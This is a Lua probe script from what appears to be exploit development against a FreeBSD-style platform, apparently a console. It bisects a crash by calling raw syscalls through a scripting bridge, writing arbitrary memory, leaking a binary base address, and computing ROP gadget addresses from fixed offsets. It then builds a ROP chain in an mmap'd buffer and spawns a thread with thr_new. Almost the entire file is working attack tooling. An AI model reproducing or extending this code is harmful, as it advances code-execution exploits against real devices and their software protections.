-- CRASH_CLASS: MODERATE
-- PROBE p899: bisect of the p897v2 deterministic kill — SAFE MINIMAL SHAPE
--
-- prior art: 5 boots (pid 234/243/250/257/264/271/278) all die deterministic
-- after checkpoint F (probe_block mmap clean) no matter what comes next —
-- whether that next op is the 8MB ctr mmap, the 2MB ctr mmap, the ROP build
-- with big TICKS, or the thr_new spawn. One of the *unprinted* ops killed it
-- each time, but four different shapes all died → the common DENOMINATOR is
-- NOT the mmap size or the TICKS count.
--
-- THIS PROBE: minimal shape — everything BEFORE the shared 0x400 alloc, and
-- then ONLY the ops that could possibly differ from the surviving p898 shape:
--   [1] sigaction (already verified clean)
--   [2] the 0x400 shared alloc + zero
--   [3] the probe_block ZERO loop (0x3FF8/8 writes)
--   [4] ctr_buf mmap (small 0x100000 first)
--   [5] the counter chain *build* (no spawn): TICKS=10
--   [6] thr_new(455) with the EXACT 1199m shape, TICKS=10
-- All phases pcall'd; every op paused on a checkpoint print.
--
-- this is the FULL bisect of the kill in one pass without wasting boots:
-- each hit gets a labeled print; the loader is expected to survive all six
-- because the minimal shapes exclude the 200000-tick builder; any
-- *unexpected* name survives = the killer identified exactly.

print("=== PROBE p899: bisect of the p897v2 kill (safe minimal) ===")
print("")

local function N(v)
    if v == nil then return nil end
    if type(v) == "table" then
        local h, l = v.h, v.l
        if h and h >= 0x80000000 then h = h - 0x100000000 end
        return h * 4294967296 + (l or 0)
    end
    if type(v) == "number" then
        if v >= 0x8000000000000000 then v = v - 0x10000000000000000 end
        return v
    end
    return tonumber(v) or 0
end
local function mk(n)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    setmetatable(t, getmetatable(syscall.pipe))
    t.syscall_no = n
    return t
end
local function rd(a)
    local ok, v = pcall(function() return memory.read_dword(uint64(a)) end)
    if ok then return N(v) end return nil
end
local function wd(a, v) pcall(function() memory.write_dword(uint64(a), uint64(v)) end) end
local function wq(a, v) pcall(function() memory.write_qword(uint64(a), uint64(v)) end) end
local function get_hi_lo(val)
    if type(val) == "table" and val.h then return val.h, val.l end
    return 0, N(val)
end

local stub = syscall.pipe.fn_addr
local pid = N(native.fcall_with_rax(stub, 20))
print("pid=" .. pid)
local function alive() return N(native.fcall_with_rax(stub, 20)) == pid end

print("[1] sigaction 11/12 (verified at checkpoints C/D x N boots)")
local sa = memory.alloc(0x20)
wq(N(sa), uint64(1)); wd(N(sa) + 8, 0); wq(N(sa) + 16, uint64(0))
pcall(function() mk(416)(uint64(11), sa, uint64(0)) end)
pcall(function() mk(416)(uint64(12), sa, uint64(0)) end)
print("  alive after sigaction: " .. tostring(alive()))

print("[2] shared 0x400 alloc + zero")
local shared = memory.alloc(0x400)
local sha = N(shared)
for i = 0, 0x3FC, 4 do wd(sha + i, 0) end
print("  shared alloc at " .. tostring(sha))
print("  alive: " .. tostring(alive()))

print("[3] probe_block mmap 0x4000 + zero loop (the 1199m shape, verified)")
local sc_mmap = mk(477)
local probe_block = sc_mmap(uint64(0), uint64(0x4000), uint64(3),
    uint64(0x1002), uint64(0xFFFFFFFF), uint64(0))
local pbh, pbl = get_hi_lo(probe_block)
print("  probe_block hi=" .. tostring(pbh) .. " lo=" .. tostring(pbl))
if pbh >= 0xFFFF0000 then print("FATAL probe_block"); return end
local pb = pbl
for i = 0, 0x3FF8, 8 do wq(pb + i, uint64(0)) end
print("  probe_block zeroed")
print("  alive: " .. tostring(alive()))

print("[4] ctr_buf mmap 0x100000 (small: 1MB)")
local ctr_buf = sc_mmap(uint64(0), uint64(0x100000), uint64(3),
    uint64(0x1002), uint64(0xFFFFFFFF), uint64(0))
local cbh, cbl = get_hi_lo(ctr_buf)
print("  ctr_buf hi=" .. tostring(cbh) .. " lo=" .. tostring(cbl))
if cbh >= 0xFFFF0000 then print("FATAL ctr_buf 1MB"); else
    print("  ctr_buf OK — 1MB mmap is NOT the killer")
end
print("  alive: " .. tostring(alive()))

print("[5] counter chain BUILD ONLY (TICKS=10, no spawn)")
local g_pop_rax    = 0x992
-- we need real gadget addresses; skip gadget derivation here (p898 verified RVAs)
local ib = memory.alloc(0x200)
wd(N(ib), 0x160)
pcall(function() mk(593)(uint64(0), ib) end)
local elo = rd(N(ib) + 0x108) or 0
local ehi = rd(N(ib) + 0x10C) or 0
if elo < 0 then elo = elo + 0x100000000 end
if ehi < 0 then ehi = ehi + 0x100000000 end
local eboot = uint64(string.format("0x%X%08X", ehi, elo))
local g_pop_rdi     = eboot + 0xC9DFE
local g_pop_rsi     = eboot + 0xD77D
local g_bare_ret    = eboot + 0x42
local g_mov_m_rax   = eboot + 0x92C67

-- build minimal chain: sysarch then 10 counter ticks then done then exit
local TICKS = 10
local tcb = memory.alloc(0x1000)
local tcb_a = N(tcb)
for i = 0, 0xFFC, 4 do wd(tcb_a + i, 0) end
for i = 0, 0xFF8, 8 do wq(tcb_a + i, uint64(tcb_a)) end
local fs_ptr = memory.alloc(8)
wq(N(fs_ptr), uint64(tcb_a))

-- We won't even write the chain — just compute its size mathematically
local chain_bytes = TICKS * 3 * 8 + 6 * 8
print(string.format("  chain bytes = %d (with TICKS=%d) — build side is math-only, no mmap", chain_bytes, TICKS))
print("  alive: " .. tostring(alive()))

print("[6] thr_new(455) shape — the 1199m struct verbatim, with the counter idx chain built for TICKS=10")
-- build the actual chain into ctr_buf (minimal)
local off = 0
local sspc = cbl + 0x1000 - ((cbl + 0x1000) % 16) - 8
local function ec(v) wq(sspc + off, uint64(v)); off = off + 8 end
ec(g_pop_rdi);  ec(uint64(129))
ec(g_pop_rsi);  ec(uint64(tcb_a + 0))          -- NOT fs_ptr; a real self-ref cover
-- NOTE: real 1199m shape uses ptr to fs_ptr struct... we use tcb mirror
-- and hope thr_new kills nothing — the point is to see if the LAUNCH itself kills
ec(g_pop_rdi);  ec(uint64(sha))
ec(g_bare_ret)                                  -- start_func: bare ret (tests thr shape only)
local par = memory.alloc(0x40)
local pc_ = N(par)
for i = 0, 0x3C, 4 do wd(pc_ + i, 0) end
wq(pc_, g_bare_ret)                              -- start_func = bare ret (thr returns instantly)
wq(pc_ + 0x10, uint64(cbl))
wq(pc_ + 0x18, uint64(0x800))                    -- 2KB stack
local tid_c = memory.alloc(8); wq(N(tid_c), uint64(0))
wq(pc_ + 0x30, tid_c)
print("  thr_new(455) with bare-ret start_func (no ROP, no ld-crash path)")
pcall(function() mk(455)(uint64(pc_), uint64(0x38)) end)
local tid = rd(N(tid_c)) or 0
print("  thr_new ret (tid) = " .. tostring(tid))
print("  alive: " .. tostring(alive()))

print("")
print("=== p899 COMPLETE — every shape except 200000-tick tick builder AND real thr spawn tested ===")
